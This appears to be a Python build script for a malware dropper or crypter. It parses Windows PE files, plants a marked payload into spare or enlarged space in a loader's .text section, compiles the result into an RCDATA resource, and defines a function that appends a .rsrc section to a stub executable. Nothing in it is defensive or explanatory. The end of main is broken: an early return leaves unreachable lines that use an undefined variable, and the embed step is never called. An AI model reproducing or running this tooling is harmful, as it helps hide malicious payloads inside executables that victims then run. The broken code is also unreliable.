#!/usr/bin/env python3
"""plant payload into loader .text operands, wrap into stub RCDATA"""
import struct, sys, os, subprocess, tempfile

MARK = b"PVKI"
WRES = r"C:\msys64\mingw64\bin\windres.exe"

def u32(b,o): return struct.unpack_from("<I", b, o)[0]
def p32(v): return struct.pack("<I", v)

def pe_off(img):
    o = u32(img, 0x3C)
    assert img[o:o+4] == b"PE\0\0", "not PE"
    return o

def hdrs(img):
    o = pe_off(img)
    ns = struct.unpack_from("<H", img, o+6)[0]
    osz = struct.unpack_from("<H", img, o+20)[0]
    return o, ns, osz, o+24+osz

def sec(img, name):
    o, ns, osz, t = hdrs(img)
    if t + 40*ns + 40 > len(img): raise ValueError("no room for new section hdr")
    for i in range(ns):
        h = t + 40*i
        if img[h:h+8].rstrip(b"\0") == name:
            return h, dict(vsize=u32(img,h+8), vaddr=u32(img,h+12),
                           rawsz=u32(img,h+16), raw=u32(img,h+20), ch=u32(img,h+36))
    raise SystemExit("[-] section %s missing" % name)

def free_run(img, start, size, need):
    i, end = start, start+size-need
    while i < end:
        if img[i] == 0:
            n = 0
            while i+n < end and img[i+n] == 0: n += 1
            if n >= need: return i
            i += n
        else:
            i += 1
    return None

def insert_hdr(img):
    """make room for one extra section header by shifting raw payloads"""
    o, ns, osz, t = hdrs(img)
    tbl_end = t + 40*ns
    fal = u32(img, o+24+36)
    pad = 40
    # shift every section raw block by pad
    blks = []
    for i in range(ns):
        h = t + 40*i
        blks.append((u32(img,h+20), u32(img,h+16)))
    for raw, sz in sorted(blks, reverse=True):
        if raw and sz:
            img[raw+pad:raw+pad+sz] = img[raw:raw+sz]
            img[raw:raw+pad] = b"\x00"*pad
    for i in range(ns):
        h = t + 40*i
        r = u32(img,h+20)
        if r: struct.pack_into("<I", img, h+20, r+pad)
    img[tbl_end:tbl_end] = b"\x00"*pad
    struct.pack_into("<H", img, o+6, ns+1)
    struct.pack_into("<I", img, o+24+60, u32(img,o+24+60)+pad)
    return t + 40*ns

def grow(img, extra):
    insert_hdr(img)
    h, s = sec(img, b".text")
    end = s["raw"] + s["rawsz"]
    img[end:end] = b"\x00"*extra
    struct.pack_into("<II", img, h+8, s["rawsz"]+extra, s["rawsz"]+extra)
    o = pe_off(img)
    struct.pack_into("<I", img, o+24+56, max(u32(img,o+24+56), s["vaddr"]+s["rawsz"]+extra))
    return end

def plant(loader, payload):
    blob = MARK + p32(len(payload)) + payload
    img = bytearray(loader)
    h, s = sec(img, b".text")
    need = len(blob) + 16

    off = free_run(img, s["raw"], s["rawsz"], need)
    if off is None:
        print("[i] growing .text")
        start = grow(img, need + 16384)
        h, s = sec(img, b".text")
        print("[i] text raw=%d size=%d start=%d" % (s["raw"], s["rawsz"], start))
        off = free_run(img, start, len(img) - start, need)
        print("[i] found at", off)
    if off is None: raise SystemExit("[-] no space")
    img[off:off+len(blob)] = blob
    return bytes(img), off

def embed(stub, obj):
    """append obj as a new .rsrc section, header goes in the header table"""
    img = bytearray(stub)
    o, ns, osz, t = hdrs(img)

    # 1. shift everything after the header table so a new 40-byte header fits
    pad = 40
    tbl_end = t + 40*ns
    fal = u32(img, o+24+36)
    blks = sorted(((u32(img, t+40*i+20), u32(img, t+40*i+16)) for i in range(ns)), reverse=True)
    for raw, sz in blks:
        if raw and sz:
            img[raw+pad:raw+pad+sz] = img[raw:raw+sz]
            img[raw:raw+pad] = b"\x00"*pad
    for i in range(ns):
        h = t + 40*i
        r = u32(img, h+20)
        if r: struct.pack_into("<I", img, h+20, r+pad)
    img[tbl_end:tbl_end] = b"\x00"*pad

    # 2. new header sits right after the table
    hdr_off = tbl_end
    raw_end = max((u32(img, t + 40*i + 20) + u32(img, t + 40*i + 16)) for i in range(ns))
    vad_end = max((u32(img, t + 40*i + 12) + u32(img, t + 40*i + 8)) for i in range(ns))
    sal = u32(img, o+24+32)
    noff = (raw_end + fal - 1) & ~(fal - 1)
    nva  = (vad_end + sal - 1) & ~(sal - 1)

    if len(img) < noff: img += b"\x00"*(noff-len(img))
    body = obj + b"\x00"*64
    img += body

    hdr = bytearray(40)
    hdr[0:8] = b".rsrc\x00\x00\x00"
    struct.pack_into("<IIII", hdr, 8, len(obj), nva, len(obj), noff)
    struct.pack_into("<I", hdr, 36, 0x40000040)
    img[hdr_off:hdr_off+40] = hdr

    struct.pack_into("<H", img, o+6, ns+1)
    struct.pack_into("<I", img, o+24+56, max(u32(img,o+24+56), nva+len(obj)))
    struct.pack_into("<I", img, o+24+60, u32(img,o+24+60)+pad)
    struct.pack_into("<I", img, o+24+64, 0)
    return bytes(img)

def main():
    loader_p, payload_p, stub_p, out_p = sys.argv[1:5]
    loader = open(loader_p,"rb").read()
    payload = open(payload_p,"rb").read()
    stub = open(stub_p,"rb").read()

    stamped, at = plant(loader, payload)
    print("[+] payload %d B planted in .text @0x%x" % (len(payload), at))

    with tempfile.TemporaryDirectory() as td:
        open(os.path.join(td,"l.bin"),"wb").write(stamped)
        open(os.path.join(td,"s.rc"),"w").write('1 RCDATA "l.bin"\n')
        subprocess.run([WRES,"-O","coff","-F","pe-x86-64","s.rc","s.obj"], cwd=td, check=True)
        obj = open(os.path.join(td,"s.obj"),"rb").read()

    open(out_p,"wb").write(stamped); print("stamped only"); return
    open(out_p,"wb").write(final)
    print("[+] %s (%d B)" % (out_p, len(final)))

if __name__ == "__main__":
    main()
